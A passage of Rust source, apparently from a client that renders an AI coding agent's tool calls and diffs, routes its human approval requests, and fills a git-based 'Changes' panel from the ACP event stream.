            title: f.title.clone(),
            locations: f.locations.as_ref(),
            status: f.status.map(ToolStatus::from_acp),
            raw_input: f.raw_input.clone(),
            meta: update.meta.clone().map(serde_json::Value::Object),
            content: f.content.as_ref(),
            raw_output: f.raw_output.clone(),
        };
        let tool = self.apply(tool_key(subagent, &update.tool_call_id.0), fields);
        (tool != ToolEvent::default_for(&tool.tool_id)).then(|| self.tool_event(tool))
    }

    /// A tool call now waits on a human: its new status, then the approval that points at it. The
    /// card does not wait on the workspace: the files its diff names are read afterwards
    /// ([`FileWork::Check`]), and [`Self::approval_checked`] reports what changed.
    pub fn approval_pending(
        &mut self,
        hitl_id: Uuid,
        question: &serde_json::Value,
        expires_at: Option<DateTime<Utc>>,
    ) -> Vec<Event> {
        let tool_id = approval_tool_id(question);
        let asked_by = Asker::of_question(question);
        if let Some(asker) = &asked_by
            && !tool_id.is_empty()
        {
            let record = self.tools.entry(tool_id.clone()).or_default();
            record.subagent.get_or_insert_with(|| asker.id.clone());
        }
        let mut events = Vec::with_capacity(2);
        if let Some(e) = self.set_status(&tool_id, ToolStatus::AwaitingApproval) {
            events.push(e);
        }
        let options = question
            .get("options")
            .and_then(|o| o.as_array())
            .map(|options| options.iter().filter_map(approval_option).collect());
        let paths = self.diff_files(&tool_id);
        if !paths.is_empty() {
            self.work.push(FileWork::Check {
                tool_id: tool_id.clone(),
                hitl_id,
                paths,
            });
        }
        let tag = asked_by.as_ref().map(|asker| asker.id.clone());
        events.push(self.event_in(
            tag,
            EventBody::Approval(ApprovalEvent {
                hitl_id,
                tool_id,
                status: ApprovalStatus::Pending,
                options,
                scopes: Some(APPROVAL_SCOPES.to_vec()),
                expires_at,
                asked_by,
                ..ApprovalEvent::default()
            }),
        ));
        events
    }

    /// The files of a [`FileWork::Check`] were read: a pending approval that carries only what is
    /// new about it, the `warnings`, for a client to merge by `hitl_id`. `None` when no file
    /// changed since the diff was made.
    pub fn approval_checked(
        &mut self,
        hitl_id: Uuid,
        tool_id: &str,
        changed: &[String],
    ) -> Option<Event> {
        if changed.is_empty() || self.settled.contains(&hitl_id) {
            return None;
        }
        let warnings = changed
            .iter()
            .map(|path| ApprovalWarning::changed_since_preview(path))
            .collect();
        let asked_by = self.asked_by(tool_id);
        Some(self.event_in(
            asked_by.as_ref().map(|asker| asker.id.clone()),
            EventBody::Approval(ApprovalEvent {
                hitl_id,
                tool_id: tool_id.to_owned(),
                status: ApprovalStatus::Pending,
                warnings: Some(warnings),
                asked_by,
                ..ApprovalEvent::default()
            }),
        ))
    }

    /// A pending approval ended: the approval's outcome, then the call's new status. An
    /// approved call stays `approved` until the agent reports it running.
    pub fn approval_settled(&mut self, settled: ApprovalSettled) -> Vec<Event> {
        let (chosen, tool_status) = match settled.status {
            ApprovalStatus::Approved => (Some("allow"), ToolStatus::Approved),
            ApprovalStatus::Rejected => (Some("reject"), ToolStatus::Rejected),
            ApprovalStatus::Expired => (None, ToolStatus::Expired),
            ApprovalStatus::Canceled => (None, ToolStatus::Canceled),
            ApprovalStatus::Pending => return Vec::new(),
        };
        let approved = settled.status == ApprovalStatus::Approved;
        self.settled.insert(settled.hitl_id);
        let asked_by = self.asked_by(&settled.tool_id);
        let approval = self.event_in(
            asked_by.as_ref().map(|asker| asker.id.clone()),
            EventBody::Approval(ApprovalEvent {
                hitl_id: settled.hitl_id,
                tool_id: settled.tool_id.clone(),
                status: settled.status,
                chosen,
                scope: settled.scope.filter(|_| approved),
                note: settled.note.filter(|n| !approved && !n.trim().is_empty()),
                warnings: (!settled.warnings.is_empty()).then_some(settled.warnings),
                asked_by,
                ..ApprovalEvent::default()
            }),
        );
        let mut events = vec![approval];
        if let Some(e) = self.set_status(&settled.tool_id, tool_status) {
            events.push(e);
        }
        events
    }

    /// The subagent whose call `tool_id` is, as an approval names it; `None` for the turn's own.
    fn asked_by(&self, tool_id: &str) -> Option<Asker> {
        let id = self.tools.get(tool_id)?.subagent.clone()?;
        Some(Asker {
            title: self.subagents.title(&id).map(str::to_owned),
            id,
        })
    }

    /// The subagent whose call `tool_id` is; `None` for the turn's own.
    fn owner_of(&self, tool_id: &str) -> Option<String> {
        self.tools.get(tool_id)?.subagent.clone()
    }

    /// Reads the stream wants done, oldest first. Each is asked for once.
    pub fn take_work(&mut self) -> Vec<FileWork> {
        std::mem::take(&mut self.work)
    }

    /// The MCP tools the stream wants looked up, oldest first. Each is asked for once.
    pub fn take_lookups(&mut self) -> Vec<ToolLookup> {
        std::mem::take(&mut self.lookups)
    }

    /// Whether a call's MCP lookup is asked for and not answered yet.
    pub fn facts_pending(&self, tool_id: &str) -> bool {
        self.tools
            .get(tool_id)
            .and_then(|record| record.mcp.as_ref())
            .is_some_and(McpCall::is_pending)
    }

    /// The answer to a [`ToolLookup`] for the tool `name`: what is known of it and its server, or
    /// `None` when it could not be looked up. The call is shown again with it: its arguments as a
    /// form, its risk, its facts; `None` when that changes nothing a client shows, or when the call
    /// no longer goes to a tool of that name.
    pub fn facts_found(
        &mut self,
        tool_id: &str,
        name: &str,
        found: Option<ToolFacts>,
    ) -> Option<Event> {
        let record = self.tools.get_mut(tool_id)?;
        if !record.mcp.as_mut()?.answer(name, found) {
            return None;
        }
        let mut tool = ToolEvent::default_for(tool_id);
        let mut queued = Vec::new();
        let scope = RenderScope {
            agent: &self.agent,
            session_id: &self.session_id,
            roots: &self.roots,
            tool_id,
            finished: record.status == Some(ToolStatus::Completed),
        };
        render_call(record, &scope, &mut tool, &mut queued);
        self.work.extend(queued);
        // Not `tool_event`: this decorates an earlier call, it is not a new one ending the run of
        // text before it, and the agent may already be writing its closing answer.
        let owner = self.owner_of(tool_id);
        (tool != ToolEvent::default_for(tool_id))
            .then(|| self.event_in(owner, EventBody::Tool(Box::new(tool))))
    }

    /// The files a call's diff changes (where each is now, a move's old path), each once: what an
    /// approval's card is checked against the workspace for.
    fn diff_files(&self, tool_id: &str) -> Vec<String> {
        let Some(ArgsView::Diff(view)) = self.tools.get(tool_id).and_then(|r| r.sent_args.as_ref())
        else {
            return Vec::new();
        };
        let mut seen = std::collections::HashSet::new();
        view.files
            .iter()
            .map(|f| f.base_path())
            .filter(|path| !path.is_empty() && seen.insert(*path))
            .map(str::to_owned)
            .collect()
    }

    /// The files of a [`FileWork::Read`] were read: the call's diff, exact where a read allowed,
    /// if that changed it.
    pub fn upgraded(&mut self, tool_id: &str, reads: &HashMap<String, FileRead>) -> Option<Event> {
        let record = self.tools.get_mut(tool_id)?;
        let Some(ArgsView::Diff(view)) = record.sent_args.as_ref() else {
            return None;
        };
        let mut view = view.clone();
        for file in &mut view.files {
            if let Some(read) = reads.get(file.base_path()).filter(|_| file.wants_read()) {
                *file = args::upgrade(file, read);
            }
        }
        let risk = args::risk(&args::Asked::diff(&view.files), None, &self.roots);
        let view = ArgsView::Diff(view);
        if record.sent_args.as_ref() == Some(&view) {
            return None;
        }
        let mut tool = ToolEvent::default_for(tool_id);
        tool.risk = Some(risk.clone());
        record.sent_risk = Some(risk);
        let finished = record.status == Some(ToolStatus::Completed);
        let link = finished.then_some(args::DiffLink {
            session_id: &self.session_id,
            tool_id,
        });
        tool.args = Some(shown_args(&view, link));
        record.sent_args = Some(view);
        Some(self.tool_event(tool))
    }

    /// Git's diff of a [`FileWork::GitDiff`] of `paths`: the "Changes" panel's entries for those
    /// files, and, for a call that came without a diff of its own, the change as a block on the
    /// call (or, with no repository, a note saying why there is none).
    pub fn git_diffed(&mut self, tool_id: &str, paths: &[String], diff: GitDiff) -> Vec<Event> {
        let files = match &diff {
            GitDiff::Patch { patch, truncated } => {
                let mut files = args::parse_patch(patch);
                if *truncated && let Some(last) = files.last_mut() {
                    last.truncated = Some(true);
                }
                Some(files)
            }
            GitDiff::NoRepo | GitDiff::Unavailable => None,
        };
        // Git's answer says what it was asked about only if it was asked about every path and its
        // output was not cut: otherwise a path it does not show is unknown, not unchanged.
        let complete = paths.len() <= GIT_DIFF_PATH_LIMIT
            && matches!(
                &diff,
                GitDiff::Patch {
                    truncated: false,
                    ..
                }
            );
        let mut out = Vec::new();
        if let Some(files) = &files
            && let Some(mut changes) = self.update_changes(paths, files, complete)
        {
            let link = args::DiffLink {
                session_id: &self.session_id,
                tool_id,
            };
            changes.files = args::bounded(&changes.files, Some(link));
            out.push(self.event(EventBody::Changes(changes)));
        }
        if diff == GitDiff::NoRepo {
            out.extend(self.agent_changes(tool_id));
        }
        let answered = files.is_some();
        out.extend(self.git_block(tool_id, files, &diff));
        if answered && !complete {
            out.push(self.warning("changes_incomplete", CHANGES_MAY_BE_INCOMPLETE));
        }
        out
    }

    /// Fold git's `files` for `paths` into the panel: each replaces its entry, a moved file's old
    /// entry goes, and, when git's answer was `complete`, a path it no longer shows (reverted, or
    /// created then deleted) leaves. An answer that was not complete says nothing of a path it did
    /// not show, so none leaves. `None` when the panel didn't change.
    fn update_changes(
        &mut self,
        paths: &[String],
        files: &[FileDiff],
        complete: bool,
    ) -> Option<ChangesEvent> {
        let mut changed = Vec::new();
        let mut removed = Vec::new();
        let mut forget = |changes: &mut std::collections::BTreeMap<String, FileDiff>,
                          gone: &str| {
            let keys: Vec<String> = changes
                .keys()
                .filter(|k| same_path(k, gone))
                .cloned()
                .collect();
            for key in keys {
                changes.remove(&key);
                removed.push(key);
            }
        };
        for file in files {
            if let Some(old) = &file.old_path {
                forget(&mut self.changes, old);
            }
            if self.changes.get(&file.path) != Some(file) {
                self.changes.insert(file.path.clone(), file.clone());
                changed.push(file.clone());
            }
        }
        for path in paths.iter().filter(|_| complete) {
            let shown = files.iter().any(|f| {
                same_path(&f.path, path)
                    || f.old_path.as_deref().is_some_and(|o| same_path(o, path))
            });
            if !shown {
                forget(&mut self.changes, path);
            }
        }
        removed.retain(|r| !changed.iter().any(|f| &f.path == r));
        (!changed.is_empty() || !removed.is_empty()).then_some(ChangesEvent {
            files: changed,
            removed,
            source: ChangeSource::Git,
        })
    }

    /// With no git repository, the call's own diff is all that says what it changed: the panel
    /// takes it as the agent sent it (exact where its file was read), marked as the agent's. Nothing
    /// leaves the panel: without git nothing says a file is back as it was. No file carries a link
    /// to its whole diff, which the session's diff route takes from git.
    fn agent_changes(&mut self, tool_id: &str) -> Option<Event> {
        let files = agent_files(self.tools.get(tool_id)?);
        if files.is_empty() {
            return None;
        }
        let mut changes = self.update_changes(&[], &files, false)?;
        changes.source = ChangeSource::Agent;
        changes.files = args::bounded(&changes.files, None);
        Some(self.event(EventBody::Changes(changes)))
    }

    /// The block a call without a diff of its own gets from git: the change, when it shows
    /// something the call's `args` don't; with no repository, a note saying so. A call that sent
    /// its own diff already shows it, and git's view is in the panel.
    fn git_block(
        &mut self,
        tool_id: &str,
        files: Option<Vec<FileDiff>>,
        diff: &GitDiff,
    ) -> Option<Event> {
        let record = self.tools.get_mut(tool_id)?;
        if !record.proposed.is_empty() {
            return None;
        }
        let block = match (files, diff) {
            (Some(files), _) => {
                let shown = match record.sent_args.as_ref() {
                    Some(ArgsView::Diff(view)) => same_change(&view.files, &files),
                    _ => false,
                };
                if files.is_empty() || shown {
                    return None;
                }
                let link = args::DiffLink {
                    session_id: &self.session_id,
                    tool_id,
                };
                Block::Diff {
                    files: args::bounded(&files, Some(link)),
                }
            }
            (None, GitDiff::NoRepo) if record.sent_blocks.is_empty() => Block::Raw {
                output: None,
                note: Some("No git repo, so no diff could be built.".to_owned()),
            },
            (None, _) => return None,
        };
        if record.sent_blocks.contains(&block) {
            return None;
        }
        record.sent_blocks.push(block.clone());
        let mut tool = ToolEvent::default_for(tool_id);
        tool.blocks = Some(vec![block]);
        Some(self.tool_event(tool))
    }

    fn set_status(&mut self, tool_id: &str, status: ToolStatus) -> Option<Event> {
        if tool_id.is_empty() {
            return None;
        }
        let record = self.tools.entry(tool_id.to_owned()).or_default();
        if record.status == Some(status) {
            return None;
        }
        record.status = Some(status);
        let mut tool = ToolEvent::default_for(tool_id);
        tool.status = Some(status);
        if status.is_terminal() {
            tool.ended_at = Some(Utc::now());
        }
        Some(self.tool_event(tool))
    }

    fn tool_event(&mut self, tool: ToolEvent) -> Event {
        let owner = self.owner_of(&tool.tool_id);
        // A call of the turn's own ends the run of text before it, so that text isn't the closing
        // answer. A subagent's call is not part of the turn's text.
        if owner.is_none() {
            self.tail.clear();
        }
        self.event_in(owner, EventBody::Tool(Box::new(tool)))
    }

    /// Fold `fields` into the record for `tool_id` and return what changed.
    fn apply(&mut self, tool_id: String, fields: ToolFields<'_>) -> ToolEvent {
        let now = Utc::now();
        let agent = self.agent.clone();
        let session_id = self.session_id.clone();
        let mut queued = Vec::new();
        if !self.tools.contains_key(&tool_id) {
            self.order.push(tool_id.clone());
        }
        // Codex streams a command's output in `_meta`; that is the terminal's, not the call's input.
        let (meta, streamed) = split_terminal_meta(fields.meta);
        let streamed_ids = absorb_terminal_meta(&mut self.terminals, streamed);
        let record = self.tools.entry(tool_id.clone()).or_default();
        if record.subagent.is_none() {
            record.subagent = fields.subagent.map(str::to_owned);
        }
        let mut tool = ToolEvent::default_for(&tool_id);
        tool.tool_name = changed(&mut record.name, fields.name);
        // The files a call starts from are an input to its view (a path list, a Codex move's source).
        let mut locations_changed = false;
        if let Some(locations) = fields.locations {
            let locations: Vec<Location> = locations.iter().map(location).collect();
            locations_changed = record.locations != locations;
            record.locations = locations;
            tool.locations = Some(record.locations.clone());
        }

        // What the call will do: rendered again whenever an input to the view changes.
        let mut inputs_changed = locations_changed;
        if fields.kind.is_some() && record.acp_kind != fields.kind {
            record.acp_kind = fields.kind;
            inputs_changed = true;
        }
        if fields.raw_input.is_some() && record.raw_input != fields.raw_input {
            record.raw_input = fields.raw_input;
            inputs_changed = true;
        }
        if meta.is_some() && record.meta != meta {
            record.meta = meta;
            inputs_changed = true;
        }
        // A skill load is titled by its skill, not by the adapter's `Load skill: <name>`.
        let title = skill_of(record).or(fields.title);
        tool.title = changed(&mut record.title, title);
        // The agent's first diffs, before the call runs, are its proposal and go in `args`. A
        // diff reported later is the change as applied: a block, when it differs.
        let diffs: Vec<AcpDiff> = fields
            .content
            .into_iter()
            .flatten()
            .filter_map(acp_diff)
            .collect();
        let declared: Vec<DeclaredChange> = fields
            .content
            .into_iter()
            .flatten()
            .filter_map(declared_change)
            .collect();
        let mut applied = Vec::new();
        if !diffs.is_empty() {
            if record.proposed.is_empty() && !record.status.is_some_and(started) {
                record.proposed = diffs;
                record.declared = declared;
                inputs_changed = true;
            } else {
                applied = diffs
                    .into_iter()
                    .filter(|d| !record.proposed.contains(d))
                    .collect();
                if !applied.is_empty() {
                    record.applied.clone_from(&applied);
                }
            }
        }
        inputs_changed |= McpCall::read(
            &mut record.mcp,
            record.meta.as_ref(),
            record.title.as_deref(),
            record.raw_input.as_ref(),
        );
        if let Some(name) = record.mcp.as_mut().and_then(McpCall::lookup_wanted) {
            self.lookups.push(ToolLookup {
                tool_id: tool_id.clone(),
                name,
            });
        }
        if inputs_changed {
            let scope = RenderScope {
                agent: &agent,
                session_id: &session_id,
                roots: &self.roots,
                tool_id: &tool_id,
                finished: fields.status == Some(ToolStatus::Completed)
                    || record.status == Some(ToolStatus::Completed),
            };
            render_call(record, &scope, &mut tool, &mut queued);
        }
        tool.delegation = send_delegation(record);

        if let Some(status) = fields.status
            && record.status != Some(status)
        {
            if status == ToolStatus::InProgress && !record.status.is_some_and(started) {
                tool.started_at = Some(now);
            }
            if status.is_terminal() {
                tool.ended_at = Some(now);
            }
            record.status = Some(status);
            tool.status = Some(status);
            // An edit finished: git shows what it changed, for the "Changes" panel (and as the
            // call's diff when it sent none).
            let edits = matches!(record.acp_kind.as_deref(), Some("edit" | "delete" | "move"));
            if status == ToolStatus::Completed && edits && !record.git_asked {
                let paths = touched(record);
                if !paths.is_empty() {
                    record.git_asked = true;
                    queued.push(FileWork::GitDiff {
                        tool_id: tool_id.clone(),
                        paths,
                    });
                }
            }
        }
        if fields.raw_output.is_some() {
            record.raw_output = fields.raw_output;
        }

        let command = match record.sent_args.as_ref() {
            Some(ArgsView::Command(view)) => Some((view.cmd.clone(), view.cwd.clone())),
            _ => None,
        };
        let mut authorization = None;
        let applied_kind = record.acp_kind.clone().unwrap_or_default();
        let mut new_blocks: Vec<Block> = fields
            .content
            .into_iter()
            .flatten()
            .filter_map(block_of)
            .map(|block| match block {
                // A terminal is shown with whatever is already known of it.
                Block::Terminal(mut terminal) => {
                    if let Some(known) = self.terminals.get(&terminal.terminal_id) {
                        terminal.merge(&known.block);
                        if authorization.is_none() {
                            authorization.clone_from(&known.authorization);
                        }
                    }
                    if terminal.command.is_none()
                        && let Some((cmd, cwd)) = &command
                    {
                        terminal.command = Some(cmd.clone());
                        terminal.cwd = terminal.cwd.take().or_else(|| cwd.clone());
                    }
                    Block::Terminal(terminal)
                }
                other => other,
            })
            .chain((!applied.is_empty()).then(|| {
                let files: Vec<FileDiff> = args::acp_files(&applied, &applied_kind);
                let link = args::DiffLink {
                    session_id: &session_id,
                    tool_id: &tool_id,
                };
                Block::Diff {
                    files: args::bounded(&files, Some(link)),
                }
            }))
            .filter(|b| !record.sent_blocks.contains(b))
            .collect();
        // Terminals already on the call whose streamed output moved on.
        let mut replaced = Vec::new();
        for id in &streamed_ids {
            if let Some(known) = self.terminals.get(id) {
                if authorization.is_none() {
                    authorization.clone_from(&known.authorization);
                }
                replaced.extend(replace_terminal(record, &known.block));
            }
        }
        tool.authorization = changed_authorization(record, authorization);
        let finished = tool.status.is_some_and(ToolStatus::is_terminal);
        if finished
            && new_blocks.is_empty()
            && record.sent_blocks.is_empty()
            && let Some(output) = record.raw_output.take()
        {
            new_blocks.push(Block::Raw {
                output: Some(output),
                note: None,
            });
        }
        if !new_blocks.is_empty() {
            record.sent_blocks.extend(new_blocks.iter().cloned());
        }
        new_blocks.extend(replaced);
        if !new_blocks.is_empty() {
            tool.blocks = Some(new_blocks);
        }
        self.work.extend(queued);
        tool
    }
}

/// Where a call is rendered, for what its view depends on beside the call itself.
struct RenderScope<'a> {
    agent: &'a str,
    session_id: &'a str,
    /// The session's own directories, which the call's risk is judged against.
    roots: &'a WorkspaceRoots,
    tool_id: &'a str,
    /// Whether the call has finished: only then is its change in the workspace to fetch whole.
    finished: bool,
}

/// Render the call again, an input to its view or what is known of its MCP tool having changed,
/// and put on `tool` what a client has not been sent: `args`, `risk`, the kind, the MCP facts.
/// Files a diff wants read go on `queued`.
fn render_call(
    record: &mut ToolRecord,
    scope: &RenderScope<'_>,
    tool: &mut ToolEvent,
    queued: &mut Vec<FileWork>,
) {
    let acp_kind = record
        .acp_kind
        .clone()
        .unwrap_or_else(|| "other".to_owned());
    let call = CallInput {
        kind: &acp_kind,
        name: record.name.as_deref(),
        title: record.title.as_deref(),
        raw_input: match &record.mcp {
            Some(mcp) => mcp.arguments(record.raw_input.as_ref()),
            None => record.raw_input.as_ref(),
        },
        diffs: &record.proposed,
        declared: &record.declared,
        meta: record.meta.as_ref(),
        locations: &record.locations,
        mcp: record.mcp.as_ref().map(McpCall::input),
    };
    let rendered = args::render_args(&call);
    let kind = match skill_of(record) {
        Some(_) => SKILL_KIND.to_owned(),
        None => rendered
            .as_ref()
            .and_then(|r| r.kind)
            .map_or_else(|| acp_kind.clone(), str::to_owned),
    };
    let mut view_changed = false;
    let asked = match rendered {
        Some(rendered) => {
            view_changed = send_view(record, scope, rendered.view, tool, queued);
            Some(rendered.asked)
        }
        // An MCP call's risk rests on what is known of its tool, not on its input.
        None => record.mcp.as_ref().map(|_| args::Asked::Nothing),
    };
    if let Some(asked) = asked {
        send_risk(record, &asked, scope.roots, view_changed, tool);
    }
    send_mcp_info(record, tool);
    tool.tool_kind = changed(&mut record.kind, Some(kind));
    if let Some(kind) = &tool.tool_kind {
        tool.source = Some(ToolSource::new(scope.agent, &acp_kind, kind));
    }
}

/// Send `view` when it differs from what was sent, and queue the files its diff wants read.
/// Whether it was sent.
fn send_view(
    record: &mut ToolRecord,
    scope: &RenderScope<'_>,
    view: ArgsView,
    tool: &mut ToolEvent,
    queued: &mut Vec<FileWork>,
) -> bool {
    if record.sent_args.as_ref() == Some(&view) {
        return false;
    }
    if let ArgsView::Diff(diff) = &view {
        let paths: Vec<String> = diff
            .files
            .iter()
            .filter(|f| f.wants_read())
            .map(|f| f.base_path().to_owned())
            .collect();
        if !paths.is_empty() {
            queued.push(FileWork::Read {
                tool_id: scope.tool_id.to_owned(),
                paths,
            });
        }
    }
    let link = scope.finished.then_some(args::DiffLink {
        session_id: scope.session_id,
        tool_id: scope.tool_id,
    });
    tool.args = Some(shown_args(&view, link));
    record.sent_args = Some(view);
    true
}

/// Send the call's risk when it is new, or whenever its view was just sent. A call to an MCP tool
/// is judged on what is known of the tool (its server's facts, or that none could be found).
fn send_risk(
    record: &mut ToolRecord,
    asked: &args::Asked,
    roots: &WorkspaceRoots,
    view_changed: bool,
    tool: &mut ToolEvent,
) {
    let risk = match &record.mcp {
        Some(mcp) if mcp.is_unresolved() => args::risk(&args::Asked::McpToolUnknown, None, roots),
        Some(mcp) => args::risk(asked, mcp.found().map(|found| &found.facts), roots),
        None => args::risk(asked, None, roots),
    };
    if view_changed || record.sent_risk.as_ref() != Some(&risk) {
        tool.risk = Some(risk.clone());
        record.sent_risk = Some(risk);
    }
}

/// Send an MCP call's facts when they are new.
fn send_mcp_info(record: &mut ToolRecord, tool: &mut ToolEvent) {
    let info = record.mcp.as_ref().and_then(McpCall::info);
    if info.is_some() && record.sent_mcp != info {
        tool.mcp.clone_from(&info);
        record.sent_mcp = info;
    }
}

/// `view` as a client receives it: a diff is cut to the caps (`link` says where its whole is,
/// when the workspace holds it). The stream's own copy stays whole.
fn shown_args(view: &ArgsView, link: Option<args::DiffLink<'_>>) -> ArgsView {
    match view {
        ArgsView::Diff(diff) => ArgsView::Diff(DiffView {
            diff_source: diff.diff_source,
            files: args::bounded(&diff.files, link),
            redacted: diff.redacted.clone(),
        }),
        other => other.clone(),
    }
}

/// The parts of a tool call or an update, normalized.
struct ToolFields<'a> {
    /// The subagent whose session the call is in; `None` for the turn's own.
    subagent: Option<&'a str>,
    kind: Option<String>,
    name: Option<String>,
    title: Option<String>,
    locations: Option<&'a Vec<ToolCallLocation>>,
    status: Option<ToolStatus>,
    raw_input: Option<serde_json::Value>,
    meta: Option<serde_json::Value>,
    content: Option<&'a Vec<ToolCallContent>>,
    raw_output: Option<serde_json::Value>,
}

impl ToolEvent {
    fn default_for(tool_id: &str) -> Self {
        Self {
            tool_id: tool_id.to_owned(),
            ..Self::default()
        }
    }
}

/// The paths a call touched: its locations, then those its view names, each once.
fn touched(record: &ToolRecord) -> Vec<String> {
    let mut paths: Vec<String> = record.locations.iter().map(|l| l.path.clone()).collect();
    match record.sent_args.as_ref() {
        Some(ArgsView::Diff(view)) => {
            for f in &view.files {
                paths.extend(f.old_path.iter().cloned());
                paths.push(f.path.clone());
            }
        }
        Some(ArgsView::Paths(view)) => paths.extend(view.paths.iter().map(|l| l.path.clone())),
        _ => {}
    }
    let mut seen = std::collections::HashSet::new();
    paths.retain(|p| !p.is_empty() && seen.insert(p.clone()));
    paths
}

/// Whether git's `applied` files show the same change as the `shown` ones: the same lines
/// added and removed in each file. Git names paths from the workspace root, a view may name
/// them absolutely, so a path matches one it ends.
fn same_change(shown: &[FileDiff], applied: &[FileDiff]) -> bool {
    let changes = |f: &FileDiff| -> Vec<(args::LineKind, String)> {
        f.hunks
            .iter()
            .flat_map(|h| &h.lines)
            .filter(|l| l.t != args::LineKind::Ctx)
            .map(|l| (l.t, l.s.clone()))
            .collect()
    };
    shown.len() == applied.len()
        && applied.iter().all(|g| {
            shown
                .iter()
                .any(|s| same_path(&s.path, &g.path) && changes(s) == changes(g))
        })
}

/// Whether two names of a file are the same file. Git names paths from the workspace root, a
/// view may name them absolutely, so a path matches one it ends.
/// Whether the call shows the terminal `id`.
fn shows_terminal(record: &ToolRecord, id: &str) -> bool {
    record
        .sent_blocks
        .iter()
        .any(|b| matches!(b, Block::Terminal(t) if t.terminal_id == id))
}

/// Put `block` in place of the call's block for the same terminal; the block, when it changed.
fn replace_terminal(record: &mut ToolRecord, block: &TerminalBlock) -> Option<Block> {
    let slot = record
        .sent_blocks
        .iter_mut()
        .find(|b| matches!(b, Block::Terminal(t) if t.terminal_id == block.terminal_id))?;
    let new = Block::Terminal(block.clone());
    if *slot == new {
        return None;
    }
    *slot = new.clone();
    Some(new)
}

/// `authorization`, when it is news for the call.
fn changed_authorization(
    record: &mut ToolRecord,
    authorization: Option<Authorization>,
) -> Option<Authorization> {
    let authorization = authorization?;
    if record.authorization.as_ref() == Some(&authorization) {
        return None;
    }
    record.authorization = Some(authorization.clone());
    Some(authorization)
}

/// The keys of Codex's `_meta` that carry a command's output rather than the call's input.
const TERMINAL_META_KEYS: [&str; 3] = ["terminal_info", "terminal_output", "terminal_exit"];

/// `meta` without Codex's terminal keys, and those keys apart.
fn split_terminal_meta(
    meta: Option<serde_json::Value>,
) -> (Option<serde_json::Value>, Vec<(String, serde_json::Value)>) {
    let Some(serde_json::Value::Object(mut map)) = meta else {
        return (meta, Vec::new());
    };
    let streamed: Vec<(String, serde_json::Value)> = TERMINAL_META_KEYS
        .iter()
        .filter_map(|key| map.remove(*key).map(|v| ((*key).to_owned(), v)))
        .collect();
    let rest = (!map.is_empty()).then_some(serde_json::Value::Object(map));
    (rest, streamed)
}

/// Fold Codex's streamed terminal keys into what is known of each terminal; the terminals that
/// changed.
fn absorb_terminal_meta(
    terminals: &mut HashMap<String, KnownTerminal>,
    streamed: Vec<(String, serde_json::Value)>,
) -> Vec<String> {
    let mut touched = Vec::new();
    for (key, value) in streamed {
        let Some(id) = value.get("terminal_id").and_then(|v| v.as_str()) else {
            continue;
        };
        let block = &mut terminals
            .entry(id.to_owned())
            .or_insert_with(|| KnownTerminal {
                block: TerminalBlock::new(id),
                authorization: None,
            })
            .block;
        match key.as_str() {
            "terminal_info" => {
                if let Some(cwd) = value.get("cwd").and_then(|v| v.as_str()) {
                    block.cwd = Some(cwd.to_owned());
                }
            }
            "terminal_output" => {
                if let Some(data) = value.get("data").and_then(|v| v.as_str()) {
                    block.append(data);
                }
            }
            _ => {
                block.exit_code = value
                    .get("exit_code")
                    .and_then(serde_json::Value::as_i64)
                    .and_then(|c| i32::try_from(c).ok());
                block.signal = value
                    .get("signal")
                    .and_then(|v| v.as_str())
                    .map(str::to_owned);
            }
        }
        if !touched.iter().any(|t| t == id) {
            touched.push(id.to_owned());
        }
    }
    touched
}

fn same_path(a: &str, b: &str) -> bool {
    a == b || a.ends_with(&format!("/{b}")) || b.ends_with(&format!("/{a}"))
}

/// The tool call an approval question is about, keyed as the stream keys it: the call of the
/// subagent the question names (`subagent`), or the turn's own.
pub(crate) fn approval_tool_id(question: &serde_json::Value) -> String {
    let acp_id = question
        .pointer("/tool_call/toolCallId")
        .and_then(|v| v.as_str())
        .unwrap_or_default();
    if acp_id.is_empty() {
        return String::new();
    }
    let asker = Asker::of_question(question);
    tool_key(asker.as_ref().map(|asker| asker.id.as_str()), acp_id)
}

/// The text of a message or thought chunk, when it is non-empty text.
fn chunk_text(chunk: &ContentChunk) -> Option<&str> {
    match &chunk.content {
        ContentBlock::Text(text) if !text.text.is_empty() => Some(&text.text),
        _ => None,
    }
}

/// An ACP plan's entries as the `plan` event carries them.
pub(crate) fn plan_entries(plan: &Plan) -> Vec<PlanEntry> {
    plan.entries
        .iter()
        .map(|entry| PlanEntry {
            content: entry.content.clone(),
            priority: entry.priority.clone(),
            status: entry.status.clone(),
        })
        .collect()
}

/// The files a call changed by its own account, for a workspace git cannot answer for: its diff as
/// applied when that differs from its proposal, else its proposal as the call's view shows it.
fn agent_files(record: &ToolRecord) -> Vec<FileDiff> {
    if !record.applied.is_empty() {
        let kind = record.acp_kind.as_deref().unwrap_or("other");
        return args::acp_files(&record.applied, kind);
    }
    match record.sent_args.as_ref() {
        Some(ArgsView::Diff(view)) => view.files.clone(),
        _ => Vec::new(),
    }
}

/// The call's delegation, when it is new: see [`delegation_of`].
fn send_delegation(record: &mut ToolRecord) -> Option<Delegation> {
    let delegation = delegation_of(record.raw_input.as_ref())?;
    if record.sent_delegation.as_ref() == Some(&delegation) {
        return None;
    }
    record.sent_delegation = Some(delegation.clone());
    Some(delegation)
}

/// The delegation a call's input describes: an agent type to hand work to (`subagent_type`), with
/// the task (`prompt`) or what it is for (`description`). OpenCode's `task` tool takes exactly
/// these (`{description, prompt, subagent_type}`, ACP kind `think`), and so does Claude Code's
/// Agent/Task tool, which a client offered subagents is shown only as session messages.
fn delegation_of(raw_input: Option<&serde_json::Value>) -> Option<Delegation> {
    let input = raw_input?;
    let text = |key: &str| {
        input
            .get(key)
            .and_then(serde_json::Value::as_str)
            .map(str::trim)
            .filter(|text| !text.is_empty())
    };
    let agent = text("subagent_type")?;
    if text("prompt").is_none() && text("description").is_none() {
        return None;
    }
    Some(Delegation {
        description: text("description").map(str::to_owned),
        agent: agent.to_owned(),
    })
}

/// `new` when it differs from what was last sent (and remember it), else `None`.
fn changed(last: &mut Option<String>, new: Option<String>) -> Option<String> {
    let new = new?;
    if last.as_ref() == Some(&new) {
        return None;
    }
    *last = Some(new.clone());
    Some(new)
}

/// Whether a call in `status` has already been reported running.
fn started(status: ToolStatus) -> bool {
    !matches!(
        status,
        ToolStatus::Pending | ToolStatus::AwaitingApproval | ToolStatus::Approved
    )
}

/// The skill the call loads, once a frame has named it (`nasiko_acp_client::skill_loaded`).
fn skill_of(record: &ToolRecord) -> Option<String> {
    skill_loaded(
        record.meta.as_ref().and_then(serde_json::Value::as_object),
        record.name.as_deref(),
        record.raw_input.as_ref(),
    )
}

/// The ACP kind's wire name (`edit`, `execute`, `switch_mode`, …).
fn kind_name(kind: &ToolKind) -> String {
